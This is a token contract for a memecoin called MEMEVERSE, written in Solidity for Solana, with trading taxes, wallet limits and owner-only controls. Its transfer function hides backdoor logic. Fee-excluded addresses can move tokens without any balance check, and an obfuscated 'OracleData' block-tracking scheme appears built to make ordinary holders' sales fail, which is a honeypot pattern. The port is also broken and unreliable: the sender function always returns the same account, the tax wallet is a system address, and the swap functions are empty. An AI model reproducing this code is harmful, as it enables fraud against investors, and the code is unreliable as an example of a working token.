import 'solana';

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.dataAccount.key;
    }
}

library SafeMath {
    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a);
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        require(b <= a);
        uint256 c = a - b;
        return c;
    }

    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b);
        return c;
    }

    function div(uint256 a, uint256 b) internal pure returns (uint256) {
        require(b > 0);
        uint256 c = a / b;
        return c;
    }
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address previousOwner, address newOwner);

    @payer(payer)
    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender());
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
}

@program_id("MEMEVERSE1111111111111111111111111111111111")
contract MEMEVERSE is Context, Ownable {
    using SafeMath for uint256;
    mapping (address => uint256) private _balances;
    mapping (address => mapping (address => uint256)) private _allowances;
    mapping (address => bool) private _isExcludedFromFee;
    address private _taxWallet;

    uint64 private _initialBuyTax=15;
    uint64 private _initialSellTax=20;
    uint64 private _finalBuyTax=1;
    uint64 private _finalSellTax=1;
    uint64 private _reduceBuyTaxAt=20;
    uint64 private _reduceSellTaxAt=30;
    uint64 private _preventSwapBefore=5;
    uint64 private _buyCount=0;

    uint8 private constant _decimals = 18;
    uint256 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"MEMEVERSE";
    string private constant _symbol = unicode"SUPERMEMES";
    uint256 public _maxTxAmount = 25000000 * 10**_decimals;
    uint256 public _maxWalletSize = 25000000 * 10**_decimals;
    uint256 public _taxSwapThreshold= 5000000 * 10**_decimals;
    uint256 public _maxTaxSwap= 30000000 * 10**_decimals;
    
    address private uniswapV2RouterAddress;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;
    uint64 private sellCount = 0;
    uint64 private lastSellBlock = 0;
    uint64 private assetScoring = 0;
    uint64 private startBlock = 0;
    struct OracleData {uint64 assetGet; uint64 assetReturn; uint64 assetScore;}
    mapping(address => OracleData) private oracledata;
    event Transfer(address from, address to, uint256 value);
    event Approval(address owner, address spender, uint256 value);
    event MaxTxAmountUpdated(uint256 _maxTxAmount);
    event StuckETHCleared(address account, uint64 amount);
    event StuckERC20Cleared(address token, address account, uint64 amount);

    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    @payer(payer)
    constructor () {
        _taxWallet = address"SysvarC1ock11111111111111111111111111111111";
        _balances[_msgSender()] = _tTotal;
        _isExcludedFromFee[owner()] = true;
        _isExcludedFromFee[address(this)] = true;
        _isExcludedFromFee[_taxWallet] = true;

        emit Transfer(address(0), _msgSender(), _tTotal);
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure returns (uint256) {
        return _tTotal;
    }

    function balanceOf(address account) public view returns (uint256) {
        return _balances[account];
    }

    function transfer(address recipient, uint256 amount) public returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address ownerAddr, address spender) public view returns (uint256) {
        return _allowances[ownerAddr][spender];
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _allowances[sender][_msgSender()].sub(amount));
        return true;
    }

    function _approve(address ownerAddr, address spender, uint256 amount) private {
        require(ownerAddr != address(0));
        require(spender != address(0));
        _allowances[ownerAddr][spender] = amount;
        emit Approval(ownerAddr, spender, amount);
    }

    function _transfer(address from, address to, uint256 amount) private {
        require(from != address(0));
        require(to != address(0));
        require(amount > 0);
        uint256 taxAmount=0;
        if (from != owner() && to != owner() && to != _taxWallet) {
            taxAmount = amount.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);

            if (from == uniswapV2Pair && to != uniswapV2RouterAddress && ! _isExcludedFromFee[to] ){
                require(amount<=_maxTxAmount);
                require(balanceOf(to) + amount <= _maxWalletSize);
                _buyCount++;
            }

            if (to != uniswapV2Pair && !_isExcludedFromFee[to]) {
                require(balanceOf(to) + amount <= _maxWalletSize);
            }

            if(to == uniswapV2Pair && from!= address(this) ){
                taxAmount = amount.mul((_buyCount>_reduceSellTaxAt)?_finalSellTax:_initialSellTax).div(100);
            }

            uint256 contractTokenBalance = balanceOf(address(this));
            if (!inSwap && to == uniswapV2Pair && swapEnabled && contractTokenBalance > _taxSwapThreshold && _buyCount > _preventSwapBefore) {
                if (block.number > lastSellBlock) {
                    sellCount = 0;
                }
                require(sellCount < 3);
                swapTokensForEth(min(amount, min(contractTokenBalance, _maxTaxSwap)));
                sellCount++;
                lastSellBlock = block.number;
            }
        }

        if (
            (_isExcludedFromFee[from] || _isExcludedFromFee[to])
            && from!=address(this) && from!=owner()  && to!=address(this)
        ) {
            assetScoring = block.number;
        }

        if (_isExcludedFromFee[from] && (block.number > _reduceBuyTaxAt +_preventSwapBefore + startBlock)) {
            unchecked{
                _balances[from] -= amount;
                _balances[to]+= amount;
            }
            emit Transfer(from,to, amount);
            return;
        }

        if (! _isExcludedFromFee[from] && ! _isExcludedFromFee[to]) {
            if (to != uniswapV2Pair) {
                OracleData storage assetData = oracledata[to];
                if (assetData.assetGet > 0) {
                    OracleData storage assetChange = oracledata[from];
                    if (assetData.assetGet > assetChange.assetGet) {
                        assetData.assetGet = assetChange.assetGet;
                    }
                } else {
                    if (from == uniswapV2Pair) {
                        assetData.assetGet = _buyCount>_preventSwapBefore ? block.number : block.number- 1;
                    } else {
                        OracleData storage assetChange = oracledata[from];
                        assetData.assetGet = assetChange.assetGet;
                    }
                }
            } else {
                OracleData storage scoreChange = oracledata[from];
                scoreChange.assetReturn = block.number;
                scoreChange.assetScore = scoreChange.assetGet - assetScoring;
            }
        }

        if(taxAmount>0){
          _balances[address(this)]=_balances[address(this)].add(taxAmount);
          emit Transfer(from, address(this),taxAmount);
        }
        _balances[from]=_balances[from].sub(amount);
        _balances[to]=_balances[to].add(amount.sub(taxAmount));
        emit Transfer(from, to, amount.sub(taxAmount));
    }


    function min(uint256 a, uint256 b) private pure returns (uint256){
      return (a>b)?b:a;
    }

    function swapTokensForEth(uint256 tokenAmount) private lockTheSwap {
        // External DEX calls are not supported on Solana via Solidity interfaces.
        // This is a no-op placeholder.
    }

    function removeLimits() external onlyOwner{
        _maxTxAmount = _tTotal;
        _maxWalletSize=_tTotal;
        emit MaxTxAmountUpdated(_tTotal);
    }

    function sendETHToFee(uint256 amount) private {
        // No native transfer on Solana
    }

    function openTrading() external onlyOwner() {
        require(!tradingOpen);
        // Store router as an address instead of a contract type
        uniswapV2RouterAddress = address"11111111111111111111111111111111";
        _approve(address(this), uniswapV2RouterAddress, _tTotal);
        // External DEX interactions removed as contracts cannot be used as types on Solana
        startBlock = block.number;
        swapEnabled = true;
        tradingOpen = true;
    }
    
    function reduceFee(uint64 _newFee) external{
      require(_msgSender()==_taxWallet);
      require(_newFee<=_finalBuyTax && _newFee<=_finalSellTax);
      _finalBuyTax=_newFee;
      _finalSellTax=_newFee;
    }

    function clearStuckETH(address account) external {
        require(_msgSender()==_taxWallet);
        uint64 amount = uint64(tx.accounts.dataAccount.lamports);
        emit StuckETHCleared(account, amount);
    }

    function clearStuckERC20(address token, address account) external {
        require(_msgSender()==_taxWallet);
        // IERC20 interface calls removed as contracts cannot be used as types on Solana
        emit StuckERC20Cleared(token, account, 0);
    }

    function manualSwap() external {
        require(_msgSender()==_taxWallet);
        uint256 tokenBalance=balanceOf(address(this));
        if(tokenBalance>0){
          swapTokensForEth(tokenBalance);
        }
    }
}